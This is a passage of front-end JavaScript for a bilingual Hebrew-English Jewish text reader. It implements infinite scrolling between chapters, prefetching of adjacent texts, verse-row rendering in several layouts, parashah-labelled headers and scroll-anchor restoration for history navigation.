                    ? { ...fetched, kind: 'haftarah', haftarahHeTitle, next: '', prev: '' }
                    : fetched;
                if (!loadingHaftarah) await ensurePayloadAdjacentRefs(nextData);

                const resolved = String(nextData.ref || resolvedRef || requestedNextRef).trim();
                const resolvedKey = getRefTrackingKey(resolved);

                if (!Array.isArray(window.currentTextPayloadChain)) {
                    window.currentTextPayloadChain = window.currentTextPayload ? [window.currentTextPayload] : [];
                }

                if (!resolvedKey || !infiniteReaderState.seenRefs.has(resolvedKey)) {
                    window.currentTextPayloadChain.push(nextData);
                    if (resolvedKey) infiniteReaderState.seenRefs.add(resolvedKey);
                }

                infiniteReaderState.nextRef = String(nextData.next || '').trim();
                const nextRefKey = getRefTrackingKey(infiniteReaderState.nextRef);
                if (nextRefKey && infiniteReaderState.seenRefs.has(nextRefKey)) {
                    infiniteReaderState.nextRef = '';
                }
            } catch (/** @type {any} */ error) {
                logReliability('text-next-load-network-error', {
                    requested: requestedNextRef,
                    message: error.message,
                });
                infiniteReaderState.nextRef = '';
            } finally {
                infiniteReaderState.loading = false;
                renderCurrentTextByLayout({ preserveScroll: false });
            }
        }

        // ─── Scroll-Up Listener ──────────────────────────────────────────────────
        function setupScrollUpListener() {
            const scrollEl = getPrimaryScrollElement();
            if (!scrollEl) return;

            // getPrimaryScrollElement() can return a different node across
            // renders (window vs. #mainContainer, depending on whether the
            // container is currently the overflow owner). Removing from the
            // *new* element when the old listener lived on a different one
            // was a no-op, so stale listeners piled up on abandoned
            // elements and kept firing on residual scroll events —
            // triggering unwanted loadPreviousTextChunk() calls that made
            // the reader appear to jump back into earlier text on its own.
            if (window.readerScrollUpHandler && window.readerScrollUpListenerEl) {
                window.readerScrollUpListenerEl.removeEventListener('scroll', window.readerScrollUpHandler);
            }

            let lastScrollPos = (scrollEl === document.documentElement || scrollEl === document.body)
                ? (window.pageYOffset || 0)
                : scrollEl.scrollTop;

            if (window.readerTouchListenerEl !== scrollEl) {
                const onTouchStart = () => { readerScrollActivity.touching = true; };
                const onTouchEnd = (event) => {
                    if (!event.touches?.length) readerScrollActivity.touching = false;
                    readerScrollActivity.lastScrollAt = performance.now();
                };
                if (window.readerTouchListenerEl && window.readerTouchHandlers) {
                    const [start, end] = window.readerTouchHandlers;
                    window.readerTouchListenerEl.removeEventListener('touchstart', start);
                    window.readerTouchListenerEl.removeEventListener('touchend', end);
                    window.readerTouchListenerEl.removeEventListener('touchcancel', end);
                }
                scrollEl.addEventListener('touchstart', onTouchStart, { passive: true });
                scrollEl.addEventListener('touchend', onTouchEnd, { passive: true });
                scrollEl.addEventListener('touchcancel', onTouchEnd, { passive: true });
                window.readerTouchListenerEl = /** @type {HTMLElement} */ (scrollEl);
                window.readerTouchHandlers = [onTouchStart, onTouchEnd];
            }

            window.readerScrollUpHandler = function () {
                readerScrollActivity.lastScrollAt = performance.now();
                if (appState.currentView?.type !== 'text') return;
                const scrollPos = (scrollEl === document.documentElement || scrollEl === document.body)
                    ? (window.pageYOffset || 0)
                    : scrollEl.scrollTop;
                // Require an actual upward gesture near the top (not merely
                // "currently near the top"), so landing on a fresh chunk at
                // scrollPos 0 — or any programmatic/smooth scroll-to-top —
                // can't itself trigger an unrequested previous-chunk load.
                const scrolledUp = scrollPos < lastScrollPos;
                lastScrollPos = scrollPos;
                // Fetch a good way ahead (about two and a half screens), so the
                // chapter above is ready before a fling reaches the top.
                const viewport = scrollEl.clientHeight || window.innerHeight || 800;
                const prefetchAt = Math.max(1500, viewport * 2.5);
                if (scrolledUp && scrollPos <= prefetchAt && infiniteReaderState.prevRef && !infiniteReaderState.loadingPrev && !infiniteReaderState.loading) {
                    void loadPreviousTextChunk();
                }
            };
            window.readerScrollUpListenerEl = /** @type {HTMLElement} */ (scrollEl);
            scrollEl.addEventListener('scroll', window.readerScrollUpHandler, { passive: true });
        }

        // ─── Section Visibility Observer ─────────────────────────────────────────
        function setupSectionScrollObserver() {
            if (infiniteReaderState.sectionObserver) {
                infiniteReaderState.sectionObserver.disconnect();
                infiniteReaderState.sectionObserver = null;
            }
            const chunks = document.querySelectorAll('.reader-source-clean[data-text-chunk-index]');
            if (!chunks.length) return;

            infiniteReaderState.sectionObserver = new IntersectionObserver(() => {
                // IntersectionObserver only reports the targets whose ratio
                // just crossed a threshold, not every observed chunk -- e.g.
                // appending the next chapter delivers only *its* first entry,
                // which used to win by default before the chunk already on
                // screen (Genesis 1:5) ever got a say, flipping the URL/title
                // to it although nobody scrolled. Re-measure every observed
                // chunk's live position instead of reading the choice off
                // `entries`, so it's the same regardless of which targets
                // this particular callback batch happened to include.
                pickVisibleReaderChunk();
            }, { threshold: [0, 0.15, 0.35, 0.6, 1.0], rootMargin: '-8% 0px -35% 0px' });

            chunks.forEach(chunk => infiniteReaderState.sectionObserver.observe(chunk));
        }

        // Picks the chunk the reader is actually reading, across *all*
        // observed chunks at once: chunks stack top-to-bottom in document
        // order, so the first (topmost) one whose bottom hasn't yet
        // scrolled above a reading line near the top of the observer's own
        // active zone (the same 8%-from-top edge as its rootMargin above)
        // is the one still being read. Deciding by position rather than by
        // how much of a chunk (or a neighbour) is visible is what keeps a
        // long chunk the reader is mid-way through from losing to a short,
        // fully-visible neighbour (the intent the old ratio-vs-absolute-px
        // comparison protected) -- and unlike comparing each chunk's own
        // top, it isn't thrown off by the gap between chunks changing size
        // (e.g. a chunk gaining its own title bar once it's no longer the
        // first one, right after a chapter is prepended above it): a chunk
        // only stops "current" once its content has actually scrolled past,
        // not because of whitespace above the next one. It also doesn't
        // flip just because a new chunk was appended below (the line
        // hasn't moved, so the same chunk still hasn't finished), and it
        // keeps working when previous chapters are prepended and the
        // anchor restore moves scrollTop to compensate, since rects are
        // read live off the DOM, not off whichever entries this particular
        // callback batch happened to include.
        function pickVisibleReaderChunk() {
            const chunks = Array.from(document.querySelectorAll('.reader-source-clean[data-text-chunk-index]'))
                .map((el) => ({ idx: Number.parseInt(el.dataset.textChunkIndex, 10), rect: el.getBoundingClientRect() }))
                .filter((c) => !Number.isNaN(c.idx))
                .sort((a, b) => a.idx - b.idx);
            if (!chunks.length) return;

            const scrollEl = getPrimaryScrollElement();
            const band = scrollViewportBand(scrollEl);
            const readingLine = band.top + band.height * 0.08;

            const current = chunks.find((c) => c.rect.bottom > readingLine) || chunks.at(-1);
            const resolvedIndex = current.idx;

            if (resolvedIndex !== infiniteReaderState.currentVisibleChunkIndex) {
                infiniteReaderState.currentVisibleChunkIndex = resolvedIndex;
            }
            updateReaderButtonsForChunk(resolvedIndex);
        }

        // ─── Update Prev/Next Buttons for Visible Chunk ───────────────────────────
        // The reader's previous/next button: it steps to the neighbouring chunk
        // on the page (`inPageIndex`), else, at the end of the page, reads the
        // neighbouring text (`adjacentRef()`, looked up when it is clicked).
        function wireReaderStepButton(button, { inPageIndex, adjacentRef }) {
            if (!button) return;
            const hasStep = inPageIndex !== null || Boolean(adjacentRef());
            // A missing step stays on screen, disabled and faded (CSS), so the
            // bar never shifts between the first chapter and the rest.
            button.disabled = !hasStep;
            button.style.visibility = 'visible';
            button.onclick = hasStep ? () => {
                if (inPageIndex !== null) {
                    const target = document.querySelector(`.reader-source-clean[data-text-chunk-index="${inPageIndex}"]`);
                    if (target) target.scrollIntoView({ behavior: scrollBehavior(), block: 'start' });
                } else {
                    void readText(adjacentRef(), { skipNavigationGrid: true });
                }
            } : null;
            // The neighbouring text loads before the tap: a finger or mouse
            // on the button starts it (the click waits for it), and the next
            // text also loads when the browser is idle, since reading forward
            // is the common step. prefetchText skips Save-Data, cached texts
            // and ones already on their way.
            const neighbour = inPageIndex === null ? adjacentRef() : '';
            button.onpointerdown = neighbour ? () => prefetchText(neighbour) : null;
            button.onpointerenter = neighbour ? () => prefetchText(neighbour) : null;
            if (neighbour && button === readerNextTopBarBtn) scheduleIdlePrefetch(neighbour);
        }

        function scheduleIdlePrefetch(ref) {
            const run = () => prefetchText(ref);
            if ('requestIdleCallback' in window) window.requestIdleCallback(run, { timeout: 3000 });
            else setTimeout(run, 1200);
        }

        // Phones show the text on screen (e.g. "Genesis 1") in the middle of
        // the reader bar; it follows the chapter scrolled into view.
        function showReaderBarRef(chunk) {
            const refName = document.getElementById('readerSettingsBtnRef');
            if (!refName) return;
            refName.textContent = String((isHebrewMode() && chunk?.heRef) || chunk?.ref || '').trim();
        }

        function updateReaderButtonsForChunk(chunkIndex) {
            const chain = getCurrentTextPayloadChain();
            if (!chain.length) return;
            showReaderBarRef(chain[chunkIndex]);
            updateReaderHeaderForVisibleChunk(chunkIndex);
            wireReaderStepButton(readerPrevTopBarBtn, {
                inPageIndex: chunkIndex > 0 ? chunkIndex - 1 : null,
                adjacentRef: () => infiniteReaderState.prevRef,
            });
            wireReaderStepButton(readerNextTopBarBtn, {
                inPageIndex: chunkIndex < chain.length - 1 ? chunkIndex + 1 : null,
                adjacentRef: () => infiniteReaderState.nextRef,
            });
        }

        // ─── Load Previous Text Chunk ─────────────────────────────────────────────
        // Resolves once no finger is on the reader and it hasn't scrolled for
        // a moment (a momentum fling fires scroll events until it stops).
        function waitForReaderScrollIdle(quietMs = 140) {
            return new Promise((/** @type {(value?: unknown) => void} */ resolve) => {
                const check = () => {
                    const quietFor = performance.now() - readerScrollActivity.lastScrollAt;
                    if (!readerScrollActivity.touching && quietFor >= quietMs) {
                        resolve();
                        return;
                    }
                    setTimeout(check, Math.max(16, quietMs - quietFor));
                };
                check();
            });
        }

        async function loadPreviousTextChunk() {
            if (infiniteReaderState.loadingPrev) return;
            const requestedPrevRef = String(infiniteReaderState.prevRef || '').trim();
            if (!requestedPrevRef) return;

            const prevRefKey = getRefTrackingKey(requestedPrevRef);
            if (prevRefKey && infiniteReaderState.seenRefs.has(prevRefKey)) {
                infiniteReaderState.prevRef = '';
                return;
            }

            const generation = infiniteReaderState.generation;
            infiniteReaderState.loadingPrev = true;
            let prevData = null;

            try {
                const fetched = await fetchTextPayloadWithFallback(requestedPrevRef);
                prevData = fetched.payload;
                if (!prevData || prevData.error) {
                    logReliability('text-prev-load-error', {
                        requested: requestedPrevRef,
                        error: prevData?.error || 'unknown',
                    });
                    prevData = null;
                } else {
                    await ensurePayloadAdjacentRefs(prevData);
                    prevData.__resolvedRef = String(prevData.ref || fetched.resolvedRef || requestedPrevRef).trim();
                }
            } catch (/** @type {any} */ error) {
                logReliability('text-prev-load-network-error', {
                    requested: requestedPrevRef,
                    message: error.message,
                });
                prevData = null;
            }

            // Splice it in only while nothing is moving, so the scroll
            // correction below lands instead of being overridden by a fling.
            if (prevData) await waitForReaderScrollIdle();
            if (generation !== infiniteReaderState.generation) return;

            if (!prevData) {
                infiniteReaderState.prevRef = '';
                infiniteReaderState.loadingPrev = false;
                return;
            }

            const resolvedKey = getRefTrackingKey(prevData.__resolvedRef);
            delete prevData.__resolvedRef;

            if (!Array.isArray(window.currentTextPayloadChain)) {
                window.currentTextPayloadChain = window.currentTextPayload ? [window.currentTextPayload] : [];
            }

            if (!resolvedKey || !infiniteReaderState.seenRefs.has(resolvedKey)) {
                window.currentTextPayloadChain.unshift(prevData); // prepend
                if (resolvedKey) infiniteReaderState.seenRefs.add(resolvedKey);
                // Shift visible index forward since we prepended
                infiniteReaderState.currentVisibleChunkIndex += 1;
            }

            infiniteReaderState.prevRef = String(prevData.prev || '').trim();
            const newPrevKey = getRefTrackingKey(infiniteReaderState.prevRef);
            if (newPrevKey && infiniteReaderState.seenRefs.has(newPrevKey)) {
                infiniteReaderState.prevRef = '';
            }
            infiniteReaderState.loadingPrev = false;
            // Anchor on the verse the reader was looking at, not the absolute
            // scrollTop, so the same verse stays put under the prepended chapter.
            renderCurrentTextByLayout({ anchorToVisibleChunk: true });
        }

        function renderTextRowsForPayload(data, layout) {
            const cleanLine = (text = '') => {
                const normalized = escapeDisplayTextPreservingEmphasis(text);
                return normalized
                    .replace(/\n{2,}/g, '<br><br>')
                    .replaceAll('\n', ' ')
                    .replace(/\bG\s+OD\b/g, 'GOD')
                    .replace(/\bL\s+ORD\b/g, 'LORD');
            };

            if (!Array.isArray(data?.lines) || !data.lines.length) {
                return `<p class="text-slate-500 italic">${t('shell.no_text_content_found_for_this')}</p>`;
            }

            return data.lines.map((line, idx) => {
                const heRaw = normalizeDisplayText(line.he || '');
                const enRaw = normalizeDisplayText(line.en || '');
                return textRowMarkup(layout, {
                    he: heRaw ? cleanLine(applyHebrewDisplaySettings(line.he || '')) : '',
                    en: enRaw ? cleanLine(line.en || '') : '',
                    label: formatSegmentLabel(line.segment, idx),
                    segment: escapeHtml(String(line.segment || '')),
                    translit: appState.prefs.transliteration ? transliterationMarkup(heRaw) : '',
                });
            }).join('');
        }

        function readerHebrewBlock({ he, translit }) {
            return he
                ? `<div class="source-he reader-text-he text-start font-hebrew text-2xl lg:text-3xl leading-[1.8] lg:leading-9 py-2" dir="rtl" lang="he"><p>${he}</p>${translit}</div>`
                : '';
        }

        function readerEnglishBlock({ en }) {
            return en
                ? `<div class="source-en reader-text-en font-serif leading-relaxed py-2 text-slate-700 text-lg" dir="ltr"><p>${en}</p></div>`
                : '';
        }

        function singleColumnTextRow({ label, segment }, body) {
            return `
                <div class="source-grid segment-row reader-text-row reader-single-row grid grid-cols-1 border-b border-slate-200 last:border-b-0" data-segment="${segment}">
                    <span class="segment-label reader-row-right-label">${label}</span>
                    ${body}
                </div>
            `;
        }

        // One verse/segment row in the layout the reader chose.
        function textRowMarkup(layout, row) {
            const { he, en, label, segment, translit } = row;
            if (layout === 'english') {
                const englishLine = en
                    ? `<p>${en}</p>`
                    : `<p class="text-slate-400 italic text-sm">${t('shell.no_translation_available')}</p>`;
                return singleColumnTextRow(row, `<div class="source-en reader-text-en font-serif leading-relaxed py-2 text-slate-700 text-lg" dir="ltr">${englishLine}</div>`);
            }

            if (layout === 'hebrew') {
                const hebrewLine = he
                    ? `<p>${he}</p>${translit}`
                    : `<p class="text-slate-400 italic text-sm">${t('shell.no_hebrew_text_in_this_segment')}</p>`;
                return singleColumnTextRow(row, `<div class="source-he reader-text-he text-start font-hebrew text-2xl lg:text-3xl leading-[1.8] lg:leading-9 py-2" dir="rtl" lang="he">${hebrewLine}</div>`);
            }

            if (layout === 'interleaved') {
                // Only render blocks that have content
                const enPart = readerEnglishBlock(row).replace('source-en reader-text-en', 'source-en reader-text-en mt-2 text-start');
                return `
                    <div class="source-grid source-grid-interleaved segment-row reader-text-row reader-interleaved-row grid grid-cols-1 border-b border-slate-200 last:border-b-0" data-segment="${segment}">
                        <span class="segment-label reader-row-right-label">${label}</span>
                        ${readerHebrewBlock(row)}${enPart}
                    </div>
                `;
            }

            // Bilingual side-by-side layouts: only show columns that have content
            if (he && en) {
                const reverse = layout === 'bilingual-reverse';
                return `
                    <div class="source-grid segment-row reader-text-row reader-side-row grid grid-cols-1 lg:grid-cols-2 lg:gap-x-6 border-b border-slate-200 last:border-b-0" data-segment="${segment}">
                        <span class="segment-label reader-row-mid-label">${label}</span>
                        ${reverse ? readerEnglishBlock(row) : readerHebrewBlock(row)}
                        ${reverse ? readerHebrewBlock(row) : readerEnglishBlock(row)}
                    </div>
                `;
            }

            // Only one side has content: render full-width single column
            return singleColumnTextRow(row, he
                ? `<div class="source-he reader-text-he text-start font-hebrew text-2xl lg:text-3xl leading-[1.8] lg:leading-9 py-2" dir="rtl" lang="he"><p>${he}</p>${translit}</div>`
                : `<div class="source-en reader-text-en font-serif leading-relaxed py-2 text-slate-700 text-lg" dir="ltr"><p>${en}</p></div>`);
        }

        function hebrewSectionTail(tail) {
            return tail.replace(/(\d+)([ab])?/gi, (_, n, side) => {
                let sideLabel = '';
                if (side) sideLabel = side.toLowerCase() === 'a' ? ' ע״א' : ' ע״ב';
                return hebrewNumber(n) + sideLabel;
            });
        }

        // A chunk's header in Hebrew mode, or null when it has nothing to say.
        function hebrewChunkTitle({ titleEn, titleHe, chunkRef }) {
            // heTitle is only the book ("במדבר"); a ref with a section
            // gives the exact place ("במדבר ה׳").
            if (/\d/.test(chunkRef)) {
                const located = localizeReferenceLabel(chunkRef);
                if (located && !/[A-Za-z]/.test(located)) return located;
                // "Rashi on Genesis 1": the commentator and the work apart.
                const commentary = localizeCommentaryReferenceLabel(chunkRef);
                if (commentary && !/[A-Za-z]/.test(commentary)) return commentary;
                // Book name unknown to the local maps ("Shulchan Arukh,
                // Orach Chayim 345"): Sefaria's heTitle + the section.
                const tail = /\s(\d+[ab]?(?:[:.]\d+)*(?:-\d+[ab]?(?:[:.]\d+)*)?)$/i.exec(chunkRef)?.[1];
                if (titleHe && tail) return `${titleHe} ${hebrewSectionTail(tail)}`;
            }
            if (titleHe) return titleHe;
            if (titleEn) return localizeReferenceLabel(titleEn);
            return null;
        }

        function englishChunkTitle(chunk, { titleEn, titleHe }) {
            if (!titleEn) return null;
            if (otherLanguage()) return localizeCommentaryReferenceLabel(titleEn);
            // A Chumash chapter's header already names its parashah in
            // English, so it doesn't also need the Hebrew book name.
            if (getChunkParashaLabel(chunk)) return titleEn;
            return titleHe && titleHe !== titleEn ? `${titleEn} · ${titleHe}` : titleEn;
        }

        function getChunkDisplayTitle(chunk = {}) {
            const names = {
                titleEn: String(chunk?.title || '').trim(),
                titleHe: String(chunk?.heTitle || '').trim(),
                chunkRef: String(chunk?.ref || '').trim(),
            };
            const hebrew = isHebrewMode();
            const title = hebrew ? hebrewChunkTitle(names) : englishChunkTitle(chunk, names);
            if (title !== null) return title;

            const ref = String(chunk?.ref || '').trim();
            if (!ref) {
                return t('shell.text_section');
            }

            return localizeReferenceLabel(ref);
        }

        // The reader header: exact place plus the weekly portion, e.g.
        // "במדבר ה׳ · פרשת נשא" / "Numbers 5 · Parashat Naso".
        function getChunkHeaderTitle(chunk = {}) {
            return [getChunkDisplayTitle(chunk), getChunkParashaLabel(chunk)].filter(Boolean).join(' · ');
        }

        function getChunkDisplayRef(chunk = {}) {
            const ref = String(chunk?.ref || '').trim();
            if (!ref) return '';
            return localizeReferenceLabel(ref);
        }

        function isLikelyDuplicateLabel(primary = '', secondary = '') {
            const normalize = (value) => String(value || '')
                .toLowerCase()
                .replace(/[^a-z0-9\u0590-\u05ff\s]/gi, ' ')
                .replace(/\s+/g, ' ')
                .trim();

            const a = normalize(primary);
            const b = normalize(secondary);
            if (!a || !b) return false;
            if (a === b) return true;
            return a.includes(b) || b.includes(a);
        }

        function getChunkParashaLabel(chunk = {}) {
            const sectionRef = String(chunk?.ref || appState.currentView?.value || '').trim();
            if (!sectionRef || !hebrewRef) return '';
            if (isHebrewMode() || !otherLanguage()) return hebrewRef.parashaLabel(sectionRef, isHebrewMode() ? 'he' : 'en');
            // "Parashat Naso" / "Parashot Bamidbar–Naso" with each word in
            // the language on screen.
            const english = hebrewRef.parashaLabel(sectionRef, 'en');
            const match = /^(Parashat|Parashot)\s+/.exec(english);
            if (!match) return english;
            const names = english.slice(match[0].length).split('–').map((part) => ownNameOr(part)).join('–');
            return `${ownName(match[1]) || match[1]} ${names}`;
        }

        // True when `routeRef` points inside `chunkRef` ("Genesis.1" or
        // "Orach_Chayim.261.2" inside "Genesis 1" / "Orach Chayim 261"), so
        // a link to a specific verse/seif isn't widened to its chapter.
        function textRefWithin(routeRef, chunkRef) {
            const norm = (v) => String(v || '').replaceAll(/[._]/g, ' ').replace(/\s+/g, ' ').trim().toLowerCase();
            const inner = norm(routeRef);
            const outer = norm(chunkRef);
            if (!outer || !inner.startsWith(outer)) return false;
            const next = inner.charAt(outer.length);
            return next === '' || next === ' ' || next === ':' || next === '-';
        }

        // Keeps ?text= on the section the reader is actually looking at as
        // infinite scroll moves through chapters, so a refresh or a copied
        // URL lands there. replaceState: scrolling shouldn't add a Back entry
        // per chapter.
        // A link in another spelling -- /text/genesis.1, a Hebrew ref -- moves
        // to the API's own ref in place once the text loads (audit U-16/U-17):
        // one URL, and one canonical, per text. A click already pushes it.
        function canonicalizeTextRoute(ref) {
            const router = window.ShelahRouter;
            const canonical = String(ref || '').trim();
            if (!router || !canonical) return;
            const route = router.readRoute();
            // A verse link stays on its verse, inside the chapter shown.
            if (!route.text || route.text === canonical || textRefWithin(route.text, canonical)) return;
            router.pushRoute({ text: canonical }, { replace: true });
        }

        function syncVisibleTextRoute(chunk) {
            const router = window.ShelahRouter;
            const ref = String(chunk?.ref || '').trim();
            if (!router || !ref) return;
            const route = router.readRoute();
            if (!route.text || route.text === ref || textRefWithin(route.text, ref)) return;
            router.pushRoute({ text: ref }, { replace: true });
        }

        function updateReaderHeaderForVisibleChunk(chunkIndex) {
            if (appState.currentView?.type !== 'text') return;

            const chain = getCurrentTextPayloadChain();
            if (!chain.length) return;
            const clampedIndex = Math.min(Math.max(Number(chunkIndex) || 0, 0), chain.length - 1);
            const chunk = chain[clampedIndex] || chain[0];

            syncVisibleTextRoute(chunk);

            const titleEl = document.getElementById('readerTitle');
            const headerTitle = getChunkHeaderTitle(chunk);

            if (titleEl && headerTitle) {
                titleEl.innerText = headerTitle;
            }

            // Keep the title block clean for text views: no repeated metadata subtitle.
            setReaderSubtitle('');
        }

        // Records which rendered section sits at the top of the viewport and
        // where, so a re-render that changes content *above* it (prepending
        // the previous section) can put it back at the same on-screen spot.
        // Anchor on the first verse row the reader can see (falling back to its
        // section): a section that stops being the first one gains its sticky
        // chapter-title bar on re-render, so anchoring on the section box
        // alone still let the text inside it shift down by that bar's height.
        function readerAnchorElements() {
            return Array.from(document.querySelectorAll('#readerSources .reader-source-clean[data-text-chunk-ref]'));
        }

        // Where `el`'s top rests once the entrance animations on it and its
        // ancestors (a chunk's fade-up: translateY(8px) -> 0) have played,
        // so a position read or restored mid-entrance isn't off by their
        // travel.
        function restingViewportTop(el) {
            let top = el.getBoundingClientRect().top;
            for (let node = el; node && node !== document.body; node = node.parentElement) {
                const transform = getComputedStyle(node).transform;
                if (transform && transform !== 'none') top -= new DOMMatrixReadOnly(transform).m42;
            }
            return top;
        }

        function captureReaderChunkAnchor() {
            const target = getPrimaryScrollElement();
            const viewTop = scrollViewportBand(target).top;
            for (const chunk of readerAnchorElements()) {
                const rect = chunk.getBoundingClientRect();
                if (rect.bottom <= viewTop) continue;
                const row = Array.from(chunk.querySelectorAll('.segment-row[data-segment]'))
                    .find((el) => el.getBoundingClientRect().bottom > viewTop);
                return {
                    ref: chunk.dataset.textChunkRef,
                    segment: row?.dataset.segment || '',
                    offset: restingViewportTop(row || chunk) - viewTop,
                };
            }
            return null;
        }

        function restoreReaderChunkAnchor(anchor) {
            if (!anchor?.ref) return false;
            const chunk = readerAnchorElements().find((el) => el.dataset.textChunkRef === anchor.ref);
            if (!chunk) return false;
            const row = anchor.segment
                ? Array.from(chunk.querySelectorAll('.segment-row[data-segment]')).find((el) => el.dataset.segment === anchor.segment)
                : null;
            const target = getPrimaryScrollElement();
            const pageTarget = target === document.documentElement || target === document.body;
            const viewTop = scrollViewportBand(target).top;
            const delta = (restingViewportTop(row || chunk) - viewTop) - anchor.offset;
            if (Math.abs(delta) < 1) return true;
            // 'instant' — html has scroll-behavior:smooth, so 'auto' would
            // animate the correction and read as a jump.
            if (pageTarget) {
                window.scrollTo({ top: getPrimaryScrollTop() + delta, behavior: 'instant' });
            } else {
                target.scrollTo({ top: target.scrollTop + delta, behavior: 'instant' });
            }
            return true;
        }

        // U-7: where the reader is in the view on screen -- its scroll, and
        // for a text the verse at the top -- kept on its history entry
        // (router annotateEntry) so Back/Forward lands there again. Null
        // while a view is loading.
        function captureViewScroll() {
            const view = appState.shownView?.type;
            if (!view) return null;
            return {
                view,
                top: Math.round(getPrimaryScrollTop()),
                anchor: view === 'text' ? captureReaderChunkAnchor() : null,
            };
        }

        // Back/Forward to `view`: once it has rendered, the verse (else the
        // offset) it was left at. False when nothing was saved for it.
        function restoreViewScroll(saved, view) {
            releaseViewScroll();
            if (!saved || saved.view !== view) return false;
            window.requestAnimationFrame(() => {
                if (saved.anchor && restoreReaderChunkAnchor(saved.anchor)) return;
                const top = Math.max(0, Number(saved.top) || 0);
                const target = getPrimaryScrollElement();
                if (target === document.documentElement || target === document.body) {
                    window.scrollTo({ top, behavior: 'instant' });
                } else {
                    target.scrollTo({ top, behavior: 'instant' });
                }
            });
            return true;
        }

        // The entry on screen learns where the reader is: when scrolling
        // settles (Back/Forward from a browser button, which the page only
        // hears about afterwards, still finds it), and at once as a view
        // is left -- before its entry stops being the one on screen, which
        // a push does only after the next view is under way. Debounced: a
        // few writes a minute at most, inside Safari's replaceState limit.
        //
        // Held from leaving a view until the next one has rendered and
        // scrolled (releaseViewScroll): in between, the scroll and the
        // content belong to neither. And Back/Forward has already put
        // another entry on screen by the time the page hears of it, so
        // nothing is saved while hydrateRoute opens the view for it.
        let _viewScrollSaveTimer = 0;
        let _viewScrollHeld = false;
        let _viewScrollSaveOff = false;
        function saveViewScroll() {
            window.clearTimeout(_viewScrollSaveTimer);
            if (_viewScrollHeld || _viewScrollSaveOff) return;
            const viewScroll = captureViewScroll();
            if (viewScroll) window.ShelahRouter?.annotateEntry?.({ viewScroll });
        }
        function leaveViewScroll() {
            saveViewScroll();
            _viewScrollHeld = true;
        }
        function releaseViewScroll() {
            _viewScrollHeld = false;
        }
        function saveViewScrollSoon() {
            window.clearTimeout(_viewScrollSaveTimer);
            _viewScrollSaveTimer = window.setTimeout(saveViewScroll, 400);
        }
        window.addEventListener('scroll', saveViewScrollSoon, { passive: true });
        mainContainer?.addEventListener('scroll', saveViewScrollSoon, { passive: true });

        function setControlLabel(button, label) {
            button.setAttribute('aria-label', label);
            button.title = label;
        }

        // Header strip above the text: show it and (re)label its buttons in the page language.
        function labelReaderTopBar() {
            if (!readerTopBar) return;
            syncReaderTopBarOffset();
            readerTopBar.classList.remove('hidden');

            if (readerLibraryTopBarBtn) setControlLabel(readerLibraryTopBarBtn, t('shell.library'));

            if (readerPrevTopBarBtn) {
                readerPrevTopBarBtn.classList.remove('hidden');
                setControlLabel(readerPrevTopBarBtn, t('shell.previous_section'));
            }

            if (readerNextTopBarBtn) {
                readerNextTopBarBtn.classList.remove('hidden');
                setControlLabel(readerNextTopBarBtn, t('shell.next_section'));
            }

            if (readerCommentaryTopBarBtn) {
                setControlLabel(readerCommentaryTopBarBtn, t('shell.commentary_2'));
                updateCommentaryHintVisibility();
            }

            if (readerSettingsBtn) {
                const settingsLabel = t('shell.reader_settings');
                setControlLabel(readerSettingsBtn, settingsLabel);
                if (readerSettingsBtnLabel) {
                    readerSettingsBtnLabel.textContent = settingsLabel;
                }
                showReaderBarRef(getCurrentTextPayloadChain()[infiniteReaderState.currentVisibleChunkIndex || 0]);
            }

            syncReaderTopBarControls();
        }

        // The first section repeats the page heading, so its own title is left out.
        function isRedundantSectionHeader(index, sectionTitle, sectionRefLabel) {
            // Use the stable title snapshot from when this text was first
            // loaded, not the live #readerTitle DOM text — that drifts as
            // the user scrolls (updateReaderHeaderForVisibleChunk), which
            // previously made this redundant-header decision flip on every
            // re-render depending on scroll position.
            const currentMainTitle = String(
                window.currentTextAnchorTitle || document.getElementById('readerTitle')?.innerText || ''
            ).trim();
            return Boolean(
                index === 0
                && currentMainTitle
                && (isLikelyDuplicateLabel(sectionTitle, currentMainTitle)
                    || isLikelyDuplicateLabel(sectionRefLabel, currentMainTitle)),
            );
        }

        function sectionTitleMarkup(chunk, index) {
            const sectionTitle = getChunkDisplayTitle(chunk);
            const sectionRefLabel = getChunkDisplayRef(chunk);
            if (isRedundantSectionHeader(index, sectionTitle, sectionRefLabel)) return '';
            const showRefMeta = Boolean(sectionRefLabel && !isLikelyDuplicateLabel(sectionTitle, sectionRefLabel));
            const parashaLabel = getChunkParashaLabel(chunk);
            const parashaChip = parashaLabel
                ? `<span class="reader-parasha-chip">${escapeHtml(parashaLabel)}</span>`
                : '';
            const refMeta = showRefMeta ? `<span class="reader-source-title-ref">${escapeHtml(sectionRefLabel)}</span>` : '';
            return `
                <div class="reader-source-title mb-2">
                    <span class="reader-source-title-main">${escapeHtml(sectionTitle)}</span>
                    ${refMeta}
                    ${parashaChip}
                </div>
            `;
        }

        function renderTextSection(chunk, index, layout) {
            const sectionRows = renderTextRowsForPayload(chunk, layout);
            const sectionRef = String(chunk?.ref || appState.currentView?.value || '').trim();
            const isHaftarah = chunk?.kind === 'haftarah';
            const titleMarkup = isHaftarah
                ? `<h2 class="reader-haftarah-heading">${haftarahHeadingMarkup(sectionRef, chunk.haftarahHeTitle)}</h2>`
                : sectionTitleMarkup(chunk, index);
            return `
                <div class="reader-source-clean${isHaftarah ? ' reader-haftarah' : ''} mb-6" data-text-chunk-index="${index}" data-text-chunk-ref="${escapeHtml(getRefTrackingKey(sectionRef) || sectionRef)}"${isHaftarah ? ' data-text-chunk-kind="haftarah"' : ''}>
                    ${titleMarkup}
                    <div class="reader-source-lines">
                        ${sectionRows}
                    </div>
                </div>
            `;
        }

        function renderCurrentTextByLayout(options = {}) {
            const { preserveScroll = false, anchorToVisibleChunk = false } = options;
            const chain = getCurrentTextPayloadChain();
            const data = chain[0];
            const readerContent = document.getElementById('readerContent');
            const sourcesDiv = document.getElementById('readerSources');

            if (!data || !readerContent || !sourcesDiv) return;

            const chunkAnchor = anchorToVisibleChunk ? captureReaderChunkAnchor() : null;
            const scrollState = (preserveScroll || anchorToVisibleChunk) ? captureReaderScrollState() : null;
            const layout = getNormalizedReaderLayout();
            infiniteReaderState.currentVisibleChunkIndex = Math.min(
                Math.max(Number(infiniteReaderState.currentVisibleChunkIndex) || 0, 0),
                Math.max(chain.length - 1, 0),
            );

            readerContent.innerHTML = '';

            labelReaderTopBar();

            const sectionsMarkup = chain.map((chunk, index) => renderTextSection(chunk, index, layout)).join('');

            sourcesDiv.innerHTML = `${sectionsMarkup}${infiniteReaderStatusMarkup()}`;

            // Synchronous (pre-paint) so the prepended section never flashes
            // into view before the correction lands.
